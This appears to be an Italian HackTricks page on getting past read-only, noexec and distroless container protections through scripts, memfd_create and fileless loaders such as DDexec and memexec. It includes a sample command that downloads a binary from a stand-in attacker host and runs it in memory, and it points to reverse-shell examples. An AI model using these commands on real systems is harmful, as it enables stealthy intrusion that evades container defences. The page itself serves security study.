# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>Elusione delle protezioni FS: sola lettura / no-exec / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>Video

Nei seguenti video puoi trovare una spiegazione più approfondita delle tecniche menzionate in questa pagina:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 - Esplorare la manipolazione della memoria Linux per furtività ed elusione**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**Intrusioni furtive con DDexec-ng e dlopen() in memoria - HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>scenario di sola lettura / no-exec

In un container, puoi montare il filesystem root in sola lettura impostando **`readOnlyRootFilesystem: true`** nel contesto di sicurezza.<sup>[[3]](#references)</sup> Per esempio:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

Una root in sola lettura non rende di sola lettura i volumi montati separatamente. Docker considera **`/dev/shm`** un mount IPC, mentre opzioni di tmpfs come `rw` e `noexec` sono scelte di configurazione a runtime; controlla le opzioni di mount del container di destinazione prima di fare affidamento su uno dei due comportamenti.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> Dal punto di vista di un red team, questa combinazione può rendere difficile scaricare ed eseguire binari non già disponibili (ad esempio backdoor o strumenti di enumerazione).<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>Elusione più semplice: gli script

Un mount `noexec` impedisce l'esecuzione diretta dei binari presenti su quel mount, ma un interprete può comunque leggere e interpretare uno script. Se sono presenti `sh` o `python`, puoi quindi eseguire uno script shell o Python tramite il rispettivo interprete.<sup>[[5]](#references)</sup>

Questo non è utile quando lo strumento necessario è esso stesso un binario.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>Elusioni tramite memoria

Quando l'esecuzione diretta da un percorso montato è bloccata, un'opzione consiste nel caricare l'ELF in memoria ed eseguirlo tramite un percorso in memoria. In questo modo si evita il controllo `noexec` di quel mount, ma non si eliminano altri controlli del kernel, dei permessi o delle policy.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>Elusione tramite FD e syscall exec

Se un runtime di scripting può accedere all'interfaccia Linux pertinente, può creare un descrittore di file anonimo supportato dalla RAM con **`memfd_create(2)`**, scrivervi i byte dell'ELF e usare un percorso di esecuzione basato su un descrittore di file. Il progetto [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) genera codice Python, Perl o Ruby compresso e codificato in base64 per questo flusso di lavoro.<sup>[[6]](#references)[[7]](#references)</sup>

Al momento il progetto documenta target Python, Perl e Ruby; PHP o Node richiedono una tecnica o un'estensione specifica per il runtime, quindi l'assenza di questo generatore per un linguaggio non significa che l'esecuzione in memoria sia impossibile.<sup>[[6]](#references)[[12]](#references)</sup>

Consulta [Esecuzione fileless in Linux](../../../post-exploitation/linux-fileless-execution.md) per una panoramica più ampia dell'esecuzione di file anonimi, dei pattern di staging correlati e del rilevamento e della raccolta forense.

> [!WARNING]
> Un eseguibile normale scritto in **`/dev/shm`** resta soggetto all'impostazione **`noexec`** di quel mount; aprirlo semplicemente tramite un normale descrittore di file non modifica la policy del mount.<sup>[[5]](#references)</sup>
>
> Il metodo esatto di esecuzione in memoria dipende anche dal runtime, dall'architettura, dal kernel e dai permessi disponibili.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec) scrive uno stager e un loader nel processo della shell in esecuzione tramite **`/proc/self/mem`**, quindi trasferisce il controllo a quel codice.<sup>[[8]](#references)</sup>

Questo consente al processo di caricare un binario fornito senza dover prima collocare quel binario in un filesystem eseguibile.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** può caricare ed **eseguire** shellcode o un binario dalla **memoria**.<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

Per ulteriori informazioni su questa tecnica, consulta GitHub oppure:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec) è un'implementazione di DDexec eseguita come demone. Il demone resta in ascolto di richieste contenenti argomenti e byte grezzi del programma, crea un processo figlio per caricare ed eseguire ogni programma e mantiene il processo padre come server.<sup>[[9]](#references)</sup>

Il repository include un esempio di utilizzo di **memexec per eseguire binari da una reverse shell PHP** in [a.php](https://github.com/arget13/memexec/blob/main/a.php).<sup>[[9]](#references)</sup>

### Memdlopen

Con uno scopo simile a DDexec, [**memdlopen**](https://github.com/arget13/memdlopen) è un'implementazione fileless di `dlopen()` per un oggetto condiviso o un programma. Il relativo README documenta attualmente il supporto per ARM64, quindi verifica l'architettura di destinazione prima di utilizzarlo.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Bypass di Distroless

Per una spiegazione specifica di **che cosa sia effettivamente Distroless**, quando è utile, quando non lo è e come cambia le tecniche di post-sfruttamento nei container, consulta:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Che cos'è Distroless

Le immagini Distroless contengono solo l'applicazione e le relative dipendenze di runtime; le immagini ufficiali escludono gestori di pacchetti, shell e altri programmi tipici di una distribuzione Linux standard.<sup>[[11]](#references)</sup>

Limitare l'immagine di runtime a tali dipendenze riduce il software presente in produzione e la quantità di elementi da analizzare e monitorare.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa

In un container Distroless potresti **non trovare `sh` o `bash`** per una shell normale, né utilità comuni come `ls`, `whoami` o `id`.<sup>[[11]](#references)</sup>

> [!WARNING]
> Di conseguenza, una normale reverse shell basata su shell o un'enumerazione basata su utilità potrebbe non funzionare.<sup>[[11]](#references)</sup>

Se l'applicazione compromessa include un runtime di linguaggio (ad esempio Python per un'applicazione Flask o Node.js per un'applicazione Node), un RCE potrebbe comunque essere in grado di usare quel runtime per creare un canale di comando e ispezionare il sistema tramite le sue API.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> Usa il linguaggio di scripting disponibile per **enumerare il sistema** sfruttandone le funzionalità.<sup>[[12]](#references)</sup>

Se non sono presenti protezioni **di sola lettura/senza esecuzione** , un canale di comando potrebbe scrivere binari su un mount scrivibile ed eseguibile e avviarli; verifica prima le opzioni di mount e i permessi.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> Quando sono presenti queste protezioni, usa le **tecniche di esecuzione in memoria descritte sopra** , se consentito dal runtime, dal kernel e dai permessi.<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

Puoi trovare **esempi** di sfruttamento di vulnerabilità RCE per ottenere **reverse shell** in linguaggi di scripting ed eseguire binari dalla memoria in [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE).<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [DEF CON 31 - Esplorazione della manipolazione della memoria Linux per furtività ed elusione](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [Intrusioni furtive con DDexec-ng e dlopen() in memoria - HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Configurare un contesto di sicurezza per un pod o un container](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) - pagina del manuale di Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) - pagina del manuale di Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
